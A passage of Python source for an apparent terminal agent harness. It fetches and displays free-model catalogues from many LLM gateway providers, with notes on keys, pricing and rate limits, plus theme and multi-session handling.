            creds = nm_mod.load_credentials()
            return nm_mod.usable_free_models(creds[0] if creds else None)
        if kind == "crownllm":
            # The catalogue is public and marks free ids with :free.
            return cl_mod.usable_free_models()
        if kind == "kenari":
            # The catalogue is public and marks free models with pricing.free.
            return kn_mod.usable_free_models()
        if kind == "aihubmix":
            # Keyless as well: /api/v1/models answers 200 with no Authorization
            # header at all (857 models when this was written). The key is sent
            # when there is one so the listing matches this account.
            creds = ah_mod.load_credentials()
            return ah_mod.usable_free_models(creds[0] if creds else "")
        if kind == "beatapi":
            # Keyless: /v1/text/models is public, so the free list works before
            # /beatapi-api-setup has run. The key is sent when there is one so
            # the listing matches this account's reachable families.
            creds = bp_mod.load_credentials()
            return bp_mod.usable_free_models(creds[0] if creds else "")
        if kind == "iteracompute":
            # Keyless too: /v1/models answers with no credential, which is what
            # lets /iteracompute-models work before the key is set. Sent when
            # present so the listing matches this account.
            creds = ic_mod.load_credentials()
            return ic_mod.usable_free_models(creds[0] if creds else "")
        if kind == "infronai":
            # Keyless: the catalog at llm.onerouter.pro/v1/models answers with no
            # credential at all, so /infronai-models works before
            # /infronai-api-setup has run. Sent when present so the listing
            # matches this account's reachable models.
            creds = inf_mod.load_credentials()
            return inf_mod.usable_free_models(creds[0] if creds else "")
        if kind == "moonmath":
            # Keyless as well, and genuinely so: /models on the host is the
            # public catalog, and fetch_models sends no credential at all. The
            # key only matters for sending a turn.
            creds = mm_mod.load_credentials()
            return mm_mod.usable_free_models(creds[0] if creds else "")
        if kind == "coarena":
            # Keyless too: /api/v1/models answers 200 with no credential at all
            # (and with a bad one, measured), so the free list works before
            # /coarena-api-setup has run. The key is sent when there is one so
            # the listing matches this account.
            creds = co_mod.load_credentials()
            return co_mod.usable_free_models(creds[0] if creds else "")
        if kind == "nvidia":
            # Keyless as well: /v1/models is public. Sent when present so the
            # listing is made with the credential the turns will use. The
            # catalog lists models this account cannot call — a 404 "Function
            # not found for account" that the Models route does not disclose —
            # so the list is what exists, not what works; /nvidia-models says
            # so rather than pretending otherwise.
            creds = nv_mod.load_credentials()
            return nv_mod.chat_models(creds[0] if creds else "")
        if kind == "wandb":
            # Keyless for browsing: /v1/models answers with the key, and the
            # key is already on disk from /wandb-api-setup. Sent so the listing
            # matches what this session would be charged (nothing — free).
            creds = wb_mod.load_credentials()
            return wb_mod.chat_models(creds[0] if creds else "")
        if kind == "inferx":
            # Key-gated, like wandb and unlike NVIDIA: the Models route answers
            # 401 without the credential, so the key from /inferx-api-setup is
            # what makes this list exist at all — and the 401's message names
            # that command rather than reporting a bare status.
            creds = ix_mod.load_credentials()
            return ix_mod.chat_models(creds[0] if creds else "")
        if kind == "inferbase":
            # The public Models route answers without a key, so this list works
            # before /inferbase-api-setup has run — but the *priced* catalog is
            # key-gated, and it is the one that says which models the free plan
            # covers. Sent when present so the listing is the real one.
            creds = ib_mod.load_credentials()
            return ib_mod.usable_free_models(creds[0] if creds else "")
        if kind == "gemini":
            # Key-gated, unlike NVIDIA's: the Models route answers 404 without a
            # credential, so there is nothing to list before the key exists.
            creds = gm_mod.load_credentials()
            if creds is None:
                return None, "no key — set one with /gemini-api-setup <key>"
            return gm_mod.usable_free_models(creds[0])
        if kind == "dashpacket":
            # Key-gated, like TryFlama's: the Models route answers 403 with no
            # credential and 401 with a wrong one, so there is nothing to list
            # before the key exists. `usable_free_models` rather than
            # `free_models` for the same reason every other source's path calls
            # it — and here it deliberately does NOT filter on tool support, so
            # the whole catalogue is visible.
            creds = dp_mod.load_credentials()
            if creds is None:
                return None, "no key — set one with /dashpacket-api-setup <key>"
            return dp_mod.usable_free_models(creds[0])
        if kind == "sybil":
            # Key-gated, like TryFlama's: the Models route answers 401 without a
            # credential, so there is nothing to list before the key exists.
            creds = sb_mod.load_credentials()
            if creds is None:
                return None, "no key — set one with /sybil-api-setup <key>"
            return sb_mod.usable_free_models(creds[0])
        if kind == "nousai":
            # Key-gated, like Sybil's: the Models route answers 401 without a
            # credential, so there is nothing to list before the key exists.
            creds = ns_mod.load_credentials()
            if creds is None:
                return None, "no key — set one with /nousai-api-setup <key>"
            return ns_mod.usable_free_models(creds[0])
        if kind == "prismrouter":
            # Key-gated, and every catalog entry is free, so the whole catalog
            # is the free list — image and audio entries included.
            creds = pt_mod.load_credentials()
            if creds is None:
                return None, ("no key — set one with /prismrouter-api-setup "
                              "<key>")
            return pt_mod.usable_free_models(creds[0])
        if kind == "agentrouter":
            # Keyless: /api/pricing answers 200 with no credential at all, so
            # the catalog and its prices work before /agentrouter-api-setup has
            # run. The key is sent when there is one so the listing matches the
            # account's own group — the public catalog is filtered by group, so
            # an anonymous read sees the `default` group only.
            creds = ar_mod.load_credentials()
            return ar_mod.usable_free_models(creds[0] if creds else "")
        if kind == "deepai":
            # Key-gated, not public: the catalog answers 401 without a
            # credential, so the key is read from ZimZilla's own profile when
            # one exists. `usable_free_models` rather than `chat_models`: the
            # pane it feeds is titled FREE MODELS and the catalog also lists
            # the paid lanes, which answer 200 and spend Theos.
            creds = deepcode_mod.load_credentials()
            return deepcode_mod.usable_free_models(creds[0] if creds else "")
        if kind == "tokenharbour":
            creds = th_mod.load_credentials()
            if creds is None:
                return None, "no key"
            return th_mod.free_models(creds[0])
        if kind == "antseed":
            # Keyless, like OpenRouter's. `usable_free_models` rather than
            # `free_models`: a free model is only usable here if a free peer can
            # be pinned, because the router's trust floor refuses free peers on
            # its own — see the module header.
            return as_mod.usable_free_models()
        return None, f"no catalog for {kind}"

    def _show_models(self, kind: str, models, err: str) -> None:
        p = self.palette
        if models is None:
            self._sys_line(f"{kind}: {err}", warn=True)
            return
        label = {"openrouter": "OPENROUTER", "unorouter": "UNOROUTER",
                 "unrestricted": "UNRESTRICTED.SH", "respan": "RESPAN",
                 "numes": "NUMES", "crownllm": "CROWNLLM",
                 "kenari": "KENARI",
                 "dashpacket": "PACKET.AI TOKEN FACTORY",
                 "sybil": "SYBIL",
                 "nousai": "NOUSAI",
                 "prismrouter": "PRISMROUTER",
                 "agentrouter": "AGENTROUTER",
                 "aihubmix": "AIHUBMIX", "beatapi": "BEATAPI",
                 "iteracompute": "ITERACOMPUTE",
                 "infronai": "INFRONAI",
                 "nvidia": "NVIDIA NIM",
                 "wandb": "WANDB.AI",
                 "inferx": "INFERX",
                 "inferbase": "INFERBASE",
                 "gemini": "GOOGLE GEMINI",
                 "moonmath": "ZRO (MOONMATH.AI)",
                 "coarena": "COARENA",
                 "tokenharbour": "TOKENHARBOUR",
                 "antseed": "ANTSEED", "deepai": "DEEPAI CODE"}.get(kind, kind.upper())
        t = Text()
        # The heading is source-aware, because "FREE MODELS" is a claim and it
        # is not true of every source here. Packet.ai's Token Factory publishes
        # no price at all — it is free at launch, then billed per token — so
        # calling its catalogue a free list would be a promise this harness
        # cannot keep. AgentRouter is the same case for a different reason: it
        # funds calls from a credit balance rather than giving models away, so
        # its list is the whole priced catalogue and calling it free would be
        # wrong on every row. Every other source's list really is filtered to
        # free ids.
        heading = ("MODELS" if kind in ("dashpacket", "agentrouter")
                   else "FREE MODELS")
        t.append(f"  {label} — {heading}\n\n", style=f"bold {p.accent}")
        if not models:
            t.append(
                "  the catalogue answered with no chat model.\n"
                if kind == "dashpacket"
                else "  nothing free is usable right now.\n", style=p.amber)
            if kind in ("openrouter", "unorouter"):
                t.append(
                    "  (free models that cannot call tools are excluded — "
                    "they cannot drive this harness)\n", style=p.dim)
            if kind == "unrestricted":
                t.append(
                    "  (the catalogue is public and live, and it prices every "
                    "model in\n  dollars per million tokens. An empty list "
                    "means nothing is priced at\n  zero right now — measured: "
                    "the one zero-priced model was re-priced at\n  $0.15/$0.60 "
                    "an hour after it was first read, so this list can go from "
                    "one\n  entry to none. A zero price is not a permission "
                    "either: a model the\n  balance does not cover answers 400 "
                    "\"for paid accounts\", which is why\n  /zim-unrestricted "
                    "probes before it lands)\n",
                    style=p.dim)
            if kind == "dashpacket":
                t.append(
                    "  (the catalogue is key-gated: 403 with no credential, 401 "
                    "with a wrong\n  one, so an empty list here means the "
                    "credential was refused —\n  /dashpacket-api-setup is the "
                    "fix. Every chat model is offered, tools-capable\n  or "
                    "not; the ones without tool support are marked in the "
                    "list)\n", style=p.dim)
            if kind == "crownllm":
                t.append(
                    "  (only catalogue ids ending in :free are listed. The "
                    "catalogue is\n  public, so this works before a key exists; "
                    "an empty list means the\n  provider returned no free ids "
                    "right now, not that the source is broken.\n  Individual "
                    "free models can return provider 503s — try another)\n",
                    style=p.dim)
            if kind == "kenari":
                t.append(
                    "  (only models with pricing.free true and openai-chat are "
                    "listed.\n  The catalogue is public, so this works before a "
                    "key exists; free models\n  are RPM-limited — a 429 is "
                    "pacing, not an empty catalogue)\n", style=p.dim)
            if kind == "numes":
                t.append(
                    "  (only models with prompt AND completion priced at $0 are "
                    "listed.\n  The catalogue is key-gated, so this needs a key; "
                    "an empty list means no\n  $0 chat model is on offer right "
                    "now — not that the source is broken.\n  Numes holds an "
                    "upper bound per request, so the account needs a funded\n"
                    "  balance even for a $0 model)\n", style=p.dim)
            if kind == "respan":
                t.append(
                    "  (only models the public catalogue prices at $0 in AND $0 "
                    "out are\n  listed. An empty list means no free chat model "
                    "is in the catalogue\n  right now — not that the source is "
                    "broken. The account may still need\n  activation: a fresh "
                    "key answers $0 models with 401 activation_required\n"
                    "  until credits or a BYOK key are added)\n",
                    style=p.dim)
            if kind == "aihubmix":
                # A different exclusion, and saying the wrong one would send the
                # operator looking for a tool-calling filter that is not there.
                t.append(
                    "  (only free models that can answer a chat request are "
                    "listed — image,\n  speech, OCR and embedding models are "
                    "filtered out; tool support is\n  NOT a filter here, "
                    "because AIHubMix under-reports it)\n", style=p.dim)
            if kind == "agentrouter":
                t.append(
                    "  (the catalog is public and live, and it is filtered by "
                    "the caller's\n  group — anonymous sees the `default` group "
                    "only. An empty list means\n  the pricing route answered "
                    "with no chat-capable entry, not that the\n  source is "
                    "broken. There is no free tier: calls are paid from the\n"
                    "  account's credit balance, which /agentrouter-models "
                    "prints beside the\n  list)\n", style=p.dim)
            if kind == "beatapi":
                t.append(
                    "  (the catalog is live and the free tier is a limited-time\n"
                    "  offer — an empty list means none are on right now, not "
                    "that the\n  source is broken)\n", style=p.dim)
            if kind == "iteracompute":
                t.append(
                    "  (the catalog is live; free means the gateway's own "
                    "is_free flag.\n  The free tier is one model with a monthly "
                    "token allowance, so an\n  empty list means none is offered "
                    "right now — not that the source is\n  broken)\n",
                    style=p.dim)
            if kind == "infronai":
                t.append(
                    "  (the catalog is live; free means a zero read AND write "
                    "price, or a\n  ':free' suffix on an unpriced entry. The "
                    "free tier needs a funded\n  balance and is capped at 1000 "
                    "requests/day across all free models, so\n  an empty list "
                    "means none is offered right now — not that the source\n"
                    "  is broken)\n", style=p.dim)
            if kind == "nvidia":
                t.append(
                    "  (the catalog is public and live. 'free' here is the "
                    "developer tier:\n  calls draw on the account's trial "
                    "allowance, not a per-model price,\n  because the catalog "
                    "publishes none. An empty list means the endpoint\n"
                    "  answered with no chat-capable entries — not that the "
                    "key is wrong)\n", style=p.dim)
            if kind == "inferx":
                t.append(
                    "  (the catalog is live and key-gated: without the key "
                    "the Models route\n  answers 401, so an empty list here "
                    "means the credential was refused —\n  /inferx-api-setup "
                    "is the fix)\n", style=p.dim)
            if kind == "inferbase":
                t.append(
                    "  (the public model list answers without a key, but the "
                    "priced catalog\n  that says which models the free plan "
                    "covers is key-gated — so an empty\n  list here means "
                    "neither route answered, not that nothing is free)\n",
                    style=p.dim)
            if kind == "moonmath":
                t.append(
                    "  (the catalog is public and live. 'free' here is the Free "
                    "plan's\n  included daily usage, not a zero price — the "
                    "catalog lists a rate for\n  every model. An empty list "
                    "means the catalog answered with no chat\n  entries, not "
                    "that the key is wrong)\n", style=p.dim)
        else:
            for m in models:
                mark = "◉" if m.id == self.cfg.model else "○"
                style = f"bold {p.accent}" if m.id == self.cfg.model else p.primary
                # The id is padded to a column, but NOT truncated: the id is
                # what the operator retypes into `/model <name>`, so cutting it
                # short would hand them a name that does not exist. `:<34` alone
                # pads and never truncates, which is how an OpenRouter id longer
                # than the column (most of them are) ran straight into its own
                # blurb — `…:free` and `free · 512k ctx` rendered as `freefree`.
                # An over-long id instead wraps its blurb to the next line,
                # indented under the id.
                # For AntSeed the *pin* is what gets typed, not the bare id: the
                # router's trust floor refuses free peers, so `glm-4.5-flash`
                # answers 502 while `<peerId>@glm-4.5-flash` answers 200. Showing
                # the bare id would hand the operator a name that looks right and
                # fails on use, so the column carries the pinnable id and the
                # model name is repeated underneath when the two differ.
                shown = m.id
                if kind == "antseed":
                    pin = m.pin()
                    if pin:
                        shown = pin
                t.append(f"  {mark} {shown}", style=style)
                if len(shown) <= _MODEL_COL:
                    t.append(" " * (_MODEL_COL - len(shown) + 1))
                else:
                    t.append("\n    ")
                # UnoRouter's upstream count leads, in its own colour. The
                # number is what the operator asked for — how many channels
                # stand behind this model, i.e. whether a rate limit on one of
                # them is survivable. The colour is OUR tier, not UnoRouter's
                # status (the catalog publishes none), which is why the count is
                # printed beside the dot rather than replaced by it: a bare
                # colour would read as a health signal the gateway never issued.
                if kind == "unorouter":
                    note = getattr(m, "upstream_note", "")
                    if note:
                        t.append(note, style=_upstream_style(p, m.redundancy))
                        t.append(" · ", style=p.dim)
                t.append(m.blurb + "\n", style=p.dim)
                if kind == "antseed" and shown != m.id:
                    t.append(f"      → {m.id}\n", style=p.dim)
            t.append("\n  pick one with  ", style=p.dim)
            t.append("/model <name>\n", style=f"bold {p.primary}")
        # A non-empty error beside a real list means the fetch fell back — the
        # app's cache or the declared table, for DeepAI Code. Saying it keeps
        # a fallback from reading as a live catalog the upstream just sent.
        if err:
            t.append(f"\n  note: {err}\n", style=p.amber)
        if kind == "openrouter":
            t.append("  free = :free suffix and a zero price · tools-capable only\n",
                     style=p.dim)
        if kind == "unorouter":
            t.append(
                "  free = the catalog's own is_free · text output and "
                "tools-capable only,\n  so image, embedding and speech models "
                "are filtered out\n",
                style=p.dim)
            # The upstream count is the reason this list is sorted the way it
            # is, so the legend has to say what the number means AND what the
            # colour does not. Both halves matter: without the first, the
            # operator cannot use it; without the second, a colour gets read as
            # a health dot UnoRouter never publishes.
            t.append("\n  upstreams = how many channels can serve this model. "
                     "One channel means\n  a rate limit there is the end of the "
                     "request, not a retry elsewhere —\n  which is why the "
                     "single-channel models at the bottom are the ones that\n"
                     "  stall. Sorted most-redundant first.\n", style=p.dim)
            t.append("  the colour is this harness's read of that count, ",
                     style=p.dim)
            t.append("not UnoRouter's status", style=f"bold {p.amber}")
            t.append(" — it publishes none\n", style=p.dim)
        if kind == "antseed":
            t.append(
                "  free = a seller charging 0 in and 0 out · the id shown is "
                "pinned\n  to that seller (<peerId>@<model>), because the "
                "router's trust floor\n  skips free peers on its own\n",
                style=p.dim)
        if kind == "unrestricted":
            # The three things a reader of this list would otherwise get wrong,
            # all measured against the live endpoint on 2026-11-08.
            t.append(
                "  free = priced 0 in AND 0 out · prices are the gateway's own "
                "dollars per\n  million tokens, so a paid model is exact "
                "rather than an estimate\n", style=p.dim)
            t.append(
                "  a zero price is not a permission: on a fresh account the one "
                "zero-priced\n  model answered 400 \"for paid accounts. Add "
                "credit to use it.\" while a\n  paid model answered against "
                "the $0.50 welcome credit. /zim-unrestricted\n  probes, so it "
                "lands on one that actually replies\n", style=p.dim)
            t.append(
                "  the price column moves: an hour after that reading the same "
                "catalogue\n  re-priced that model at $0.15/$0.60, so the free "
                "list went from one entry\n  to none. An empty list here means "
                "nothing is priced at zero right now —\n  not that the source "
                "is broken\n", style=p.dim)
        if kind == "prismrouter":
            t.append(
                "  every model in the catalog is free on this route · all "
                "entries are\n  listed, including image, audio and router "
                "aliases\n", style=p.dim)
        if kind == "agentrouter":
            t.append(
                "  the whole priced catalog is listed — there is no free tier "
                "here, the\n  account is funded by a credit balance (a daily "
                "$25 check-in, $50 per\n  invite). Prices are the gateway's "
                "own, worked out from its ratio table\n  rather than this "
                "harness's estimate\n", style=p.dim)
            t.append(
                "  the catalog is filtered by the caller's group: anonymous "
                "sees the\n  `default` group only, so a short list is the "
                "group filter and not a\n  broken fetch. The key is sent when "
                "there is one so the listing matches\n  this account\n",
                style=p.dim)
            t.append(
                "  Claude and GPT are rationed by the day — released at 02:00 "
                "and 11:00\n  UTC, then 402 \"Budget pool quota has been "
                "exhausted\" until the next\n  batch. DeepSeek and GLM stay "
                "available, which is why /zim-agentrouter\n  lands on a "
                "DeepSeek id\n", style=p.dim)
        if kind == "kenari":
            t.append(
                "  free = pricing.free true AND openai-chat · 23 of 110 models "
                "at the time\n  of writing. Prices are in IDR per 1M tokens, but "
                "a free model is\n  not billed; the free quota is RPM-limited. "
                "A paid id cannot be selected\n", style=p.dim)
        if kind == "dashpacket":
            t.append(
                "  every chat model the endpoint serves is listed, tools-capable "
                "or not ·\n  the catalogue publishes a window and a tool flag "
                "per entry, so a model\n  without tool support is marked \"no "
                "tools\" rather than hidden — it cannot\n  drive this harness's "
                "agent loop, and the note is what says so\n", style=p.dim)
            t.append(
                "  no price is published anywhere: Token Factory is free at "
                "launch (one\n  month), then billed per 1M tokens from the same "
                "wallet as the GPUs. So\n  /model reads free (launch) rather "
                "than a figure nothing here can know\n", style=p.dim)
            t.append(
                "  the catalogue is key-gated — 403 with no key, 401 with a "
                "wrong one — so\n  this needs the key first. Reasoning arrives "
                "as reasoning_content and is\n  billed against max_tokens, so a "
                "tiny max_tokens can return no content\n", style=p.dim)
        if kind == "crownllm":
            t.append(
                "  free = the catalogue id ends in :free · the two paid ids "
                "(runpod/kimi-k3\n  and typhoon-v2.5-30b-a3b-instruct) are "
                "never offered. It is a live\n  catalogue; free ids and "
                "provider health move\n", style=p.dim)
        if kind == "numes":
            t.append(
                "  free = prompt AND completion priced at $0 per token in the "
                "Numes\n  catalogue · only free chat models are offered; a paid "
                "id cannot be\n  selected. Prices are shown per million tokens "
                "for comparison. Numes\n  charges usage.cost and holds an upper "
                "bound per request\n", style=p.dim)
        if kind == "respan":
            t.append(
                "  free = priced 0 in AND 0 out in the public Respan catalogue · "
                "the\n  gateway takes the bare id, so provider-prefixed aliases "
                "are folded onto\n  it rather than listed twice. Only free chat "
                "models are offered; a paid\n  one cannot be selected here\n",
                style=p.dim)
            t.append(
                "  a $0 price is not an activated account: measured 2026-11-12, a "
                "fresh key\n  answered every free model with 401 "
                "activation_required until credits or\n  a BYOK key were added\n",
                style=p.dim)
        if kind == "aihubmix":
            # The two things a reader of this list would otherwise get wrong.
            # Both were measured, and both contradict what the catalog looks
            # like it is saying — the suffix that reads as free, and the
            # tool_call field that reads as "no tools".
            t.append(
                "  free = priced 0 in and 0 out · NOT the -free suffix, which "
                "is on some\n  models that charge · chat models only\n",
                style=p.dim)
            t.append(
                "  tool support is not a filter: AIHubMix leaves tool_call "
                "null on models\n  that do call tools, so filtering on it "
                "would hide working ones\n", style=p.dim)
        if kind == "beatapi":
            # Two things a reader would otherwise get wrong, both stated by
            # BeatAPI's own docs rather than inferred here.
            t.append(
                "  free = a -free id in the catalog's free family · the catalog "
                "is live,\n  so the set moves; the ids are rate limited and "
                "limited-time\n", style=p.dim)
            t.append(
                "  tool support is not a filter: free entries publish no "
                "capabilities, so\n  the flag beside a free model is borrowed "
                "from its paid sibling — advisory,\n  and used only to order "
                "the list, never to hide a model\n", style=p.dim)
        if kind == "iteracompute":
            # The two facts the gateway's own docs state, both of which change
            # how a reader should treat this list.
            t.append(
                "  free = the catalog's own is_free · the free tier is 30M "
                "tokens per UTC\n  month on the free model, shared by every "
                "key on the account\n", style=p.dim)
            t.append(
                "  context shown is the free tier's 128K cap, not the model's "
                "larger\n  window: an API key does not say which tier the "
                "account is on\n", style=p.dim)
        if kind == "infronai":
            # Three facts, all measured from the catalog rather than inferred:
            # what "free" means here, that the suffix alone is not it, and the
            # two limits the free tier carries.
            t.append(
                "  free = zero read AND write price · NOT the :free suffix on "
                "its own,\n  which also appears on entries the catalog leaves "
                "unpriced\n", style=p.dim)
            t.append(
                "  free models need a $5 balance (anti-abuse, not spent by "
                "free usage) and\n  share 1000 requests/day per account, "
                "resetting 00:00 UTC\n", style=p.dim)
            t.append(
                "  text output only · tool support is shown but never used to "
                "hide a\n  model, because the catalog under-reports it\n",
                style=p.dim)
        if kind == "nvidia":
            # The three things a reader of this list would otherwise get wrong,
            # all of them measured against the live endpoint on 2026-10-22.
            t.append(
                "  free = the developer tier, not a per-model price: calls draw "
                "on the\n  account's trial allowance. The catalog publishes no "
                "pricing, so nothing\n  here is billed per token\n",
                style=p.dim)
            t.append(
                "  the catalog lists models this account cannot call — those "
                "answer 404\n  \"not found for account\"; a retired one answers "
                "410; a busy one 503.\n  If a model refuses, that is why, and "
                "the message says which\n", style=p.dim)
            # Measured 2026-12-28, and the reason a /pentest-browser session
            # read as "rate limited" on every model: the 429 is a per-model
            # burst limiter that clears in seconds, and a vision model's image
            # path can be down (503 "content safety screening") while its text
            # path answers in under a second. Both are worth knowing before
            # picking a model for a screenshot-heavy session.
            t.append(
                "  a 429 here is a per-model burst limiter, not a spent "
                "allowance — it\n  clears in seconds and another model on the "
                "same key answers at once\n", style=p.dim)
            t.append(
                "  a vision model can refuse images while its text works: the "
                "screening\n  service answers 503 and the harness drops the "
                "picture, so a screenshot\n  session reads the page as text "
                "instead of failing\n", style=p.dim)
            t.append(
                "  ids are provider/model and go on the wire unchanged — no "
                "prefix to add\n", style=p.dim)
        if kind == "moonmath":
            # Two facts a reader of this list would otherwise get wrong, both
            # read from the provider's own pricing page and catalog.
            t.append(
                "  free = the Free plan's included daily usage, reset every "
                "day. The\n  catalog still lists a rate for these ids — on a "
                "paid plan they bill at it,\n  and once the daily allowance is "
                "spent a turn answers 402, not a bill\n", style=p.dim)
            t.append(
                "  the gateway serves Messages natively, so there is no proxy "
                "and no\n  translation; both the bare id and the zro/ alias "
                "are accepted on the wire\n", style=p.dim)
        if kind == "inferbase":
            # Three facts a reader of this list would otherwise get wrong, all
            # measured against the live endpoint on 2026-11-07.
            t.append(
                "  free = inside the plan's price band: at or below $2.00 per "
                "1M OUTPUT\n  tokens. It is a price rule, not a model list, so "
                "the set moves with the\n  catalog — a model above the band "
                "answers 402, and the key is still fine\n", style=p.dim)
            t.append(
                "  the free plan is also capped at 10 requests per minute on "
                "Inferbase's own\n  models (429 with a retry-after), and at "
                "100 managed requests and $0.50 of\n  usage a day\n",
                style=p.dim)
            t.append(
                "  prices shown are the catalog's published rate per 1M "
                "tokens; a free-band\n  model reads free because the plan "
                "covers it, not because it is unpriced\n", style=p.dim)
        if kind == "inferx":
            # Two facts a reader of this list would otherwise get wrong, both
            # measured against the live endpoint on 2026-11-05.
            t.append(
                "  free = the key's tenant allowance, not a per-model price: "
                "the catalog\n  publishes no rate at all (its Input/Output "
                "columns are empty). When the\n  allowance is spent a turn "
                "answers 429 \"tenant … quota exceeded\" — the key\n  itself "
                "is still fine, and this list still answers\n", style=p.dim)
            t.append(
                "  ids go on the wire unchanged, and the window comes from "
                "InferX's own\n  catalog page (the API sends none); an id it "
                "does not list plans against 256K\n", style=p.dim)
        self._chat_pane().write_block(t)
        self._refresh_model_choices()

    def _refresh_model_choices(self) -> None:
        """Re-render the completion popup against the live catalog.

        `/model <TAB>` offers whatever ``sources_mod.models_for`` reports, which
        for TokenHarbour is the fetched list. Nothing is cached in the popup, so
        there is nothing to invalidate — but the popup may be open with the old
        list showing, and this repaints it so the two agree.
        """
        try:
            popup = self._completer()
        except NoMatches:
            return
        try:
            inp = self.query_one("#input", Input)
            popup.refresh_for(inp.value, self.cfg.workdir, inp.cursor_position)
        except Exception:
            pass

    def _refresh_after_source_change(self, label: str, detail: str) -> None:
        """Repaint everything that names the model or the endpoint.

        Takes a label and a detail string rather than a Source: the local
        proxies have a port and a dataclass to describe them, TokenHarbour is a
        remote host with neither, and this only ever needed the two words.
        """
        p = self.palette
        # Same refresh _cmd_model does — HeaderBar + StatusBar carry the model.
        # set_model also clears a previous route's "cannot see images" state,
        # because switching to a vision-capable model should try pictures again.
        self.agent.set_model(self.cfg.model)
        self.query_one(HeaderBar).set_model(self.cfg.display_model)
        self._status_bar().model = self.cfg.display_model
        self._status_bar().render_bar()
        # The popup offers this endpoint's catalog on `/model <TAB>`, so it has
        # to learn the new host at the same moment the client does.
        try:
            self._completer().base_url = self.cfg.base_url
        except NoMatches:
            pass
        self._sys_line(f"source switched to {label} ({detail})", ok=True)
        t = Text()
        t.append("  ↳ ", style=p.dim)
        t.append(f"model {self.cfg.display_model}", style=p.primary)
        t.append("   ·   ", style=p.dim)
        t.append(self.cfg.base_url, style=p.dim)
        t.append("   ·   saved for next launch\n", style=p.dim)
        self._chat_pane().write_block(t)

    def _apply_palette(self) -> None:
        p = self.palette
        try:
            theme = p.rich_theme()
            self.register_theme(theme)
            # Drop custom themes left over from earlier `/theme <colour>` calls.
            # Each colour registers under its own id (`zim-custom-a020f0`), so
            # cycling through colours would otherwise grow the registry for the
            # life of the session. Only the active one is kept; the curated
            # palettes are never touched, because they are re-registered on
            # demand and their ids are stable.
            for name in [n for n in getattr(self, "_registered_themes", {})
                         if n.startswith("zim-custom-") and n != theme.name]:
                self._registered_themes.pop(name, None)
            self.theme = theme.name
            # Re-registering under the same name does NOT repaint: Textual's
            # `theme` reactive is skipped when the value it is set to is the one
            # it already holds, so the app keeps rendering the stylesheet
            # compiled against the OLD palette. That is invisible for
            # green/amber/cyan, whose theme name changes on every switch — but
            # `/theme system` re-applied after a wallpaper change re-registers
            # "zim-system" with new colours and the name is identical, so the
            # screen stays on the previous wallpaper's background. Measured:
            # the palette object updated and the rendered screen did not.
            # refresh_css() recompiles against the theme just registered, which
            # is the part the reactive would otherwise have done.
            self.refresh_css()
        except Exception:
            pass

        # Every session's widgets, not just the visible one: a background
        # session's transcript and rails are still there, and switching to it
        # after a theme change must not show the old palette.
        for session in self.book:
            for widget in (session.chat, session.loop, session.todo, session.tele):
                if widget is None:
                    continue
                try:
                    widget.apply_palette(p)
                except Exception:  # noqa: BLE001
                    pass
        try:
            self.query_one("#session-rail", SessionRail).apply_palette(p)
        except Exception:  # noqa: BLE001
            pass
        try:
            self.query_one(ZimPane).apply_palette(p)
        except Exception:
            pass
        pane = self._image_pane()
        if pane is not None:
            pane.palette = p
            pane.render_pane()

        h = self.query_one(HeaderBar)
        h.palette = p
        h.set_theme_name(self.theme_name)

        b = self._status_bar()
        b.palette = p
        b.render_bar()

        inp = self.query_one(Input)
        inp.styles.border = ("round", p.primary)
        inp.styles.color = p.primary

    def _cmd_save(self, args) -> None:
        try:
            path = session_mod.save(self.cfg, self.agent, args[0] if args else None)
            self._sys_line(f"saved session → {path}", ok=True)
        except Exception as e:  # noqa: BLE001
            self._sys_line(f"save failed: {e}", warn=True)

    # ---- sessions ---------------------------------------------------------
    def _cmd_new_session(self, args=None) -> None:
        """/new-session [name] — open another conversation beside this one.

        The new session inherits the route, the model, the mode and the workdir
        from the one you are in, and nothing else: its own agent, its own
        history, its own scope guard, its own campaign state. That is what makes
        it useful — a ``/bug-hunt`` in one session and a ``/zim-suite`` in
        another are two engagements that cannot see each other's state.

        It is created *and* switched to, because the reason to type this is
        almost always to start working in it. ``/new-session --stay`` creates it
        without switching, for the case where the point is to leave something
        running in the background.
        """
        words = [str(a) for a in (args or [])]
        stay = "--stay" in words
        words = [w for w in words if w != "--stay"]
        name = " ".join(words).strip()

        if self.book.full():
            self._sys_line(
                f"{len(self.book)} sessions is the limit — close one with "
                f"/close-session first", warn=True)
            return

        # Inherit from the session on screen, not from the calling task's: a
        # `/new-session` typed at the prompt is the same thing, but this keeps
        # the rule uniform — anything that acts on the UI asks `shown()`.
        parent = self.book.shown()
        cfg = sessions_mod.fork_config(parent.cfg)
        session = self.book.new(cfg, name=name or "")
        session.hunt_stop = asyncio.Event()
        session.agent = Agent(
            cfg,
            permission_handler=self.request_permission,
            can_peer=self._in_pane,
            peer_inbox=self._drain_peer_inbox if self._in_pane else None,
        )
        # The operator's remembered preferences and the installed skills are
        # facts about the operator and the machine, not about the conversation,
        # so the new agent starts with them already folded in.
        session.agent.memory_note = self.memory.prompt_note()
        session.agent.skills_note = parent.agent.skills_note
        session.agent.set_mode(cfg.mode)

        # Mounting is asynchronous — a widget's children do not exist until
        # Textual has composed it — so the switch has to wait for the mount to
        # land. Doing it inline would bind a TelemetryRail with no gauge in it
        # and the first `_sync_rails` would raise NoMatches.
        self._mount_and_show(session, stay=stay)

    @session_work(exclusive=False)
    async def _mount_and_show(self, session, *, stay: bool = False) -> None:
        """Mount a new session's widgets, then switch to it (or not).

        This runs as a worker spawned by the session the operator was in, so
        ``CURRENT`` is that session for the whole body. Everything that has to
        act on the *new* session — the confirmation line, the rail's marked
        row, the numbers pushed into the rail — is therefore done inside
        ``in_session(session.uid)``. Without that, ``/new-session`` reported
        itself in the transcript it was leaving and lit the wrong row.
        """
        await self._mount_session_widgets(session)
        self._refresh_session_rail()
        position = self.book.position(session)
        if stay:
            with sessions_mod.in_session(session.uid):
                self._sys_line(
                    f"session {position} created — {session.label} "
                    f"(/session {position} to switch)", ok=True)
            return
        self._switch_session(session)
        with sessions_mod.in_session(session.uid):
            self._sys_line(
                f"session {position} — {session.label} · "
                f"{session.cfg.display_model} · {session.cfg.mode}", ok=True)

    async def _mount_session_widgets(self, session) -> None:
        """Mount a new session's widgets and bind them.

        Mounted at the end of each container rather than in a fixed position:
        the containers are ordered by session, and a session created at runtime
        belongs at the end of the list. The widgets are hidden immediately —
        ``_show_session`` decides which set is visible, and a new session that
        is not switched to must not flash on screen.
        """
        cls = self._sess_class(session)
        try:
            left = self.query_one("#left-rails", Vertical)
            right = self.query_one("#right-rails", Vertical)
            main = self.query_one("#main", Horizontal)
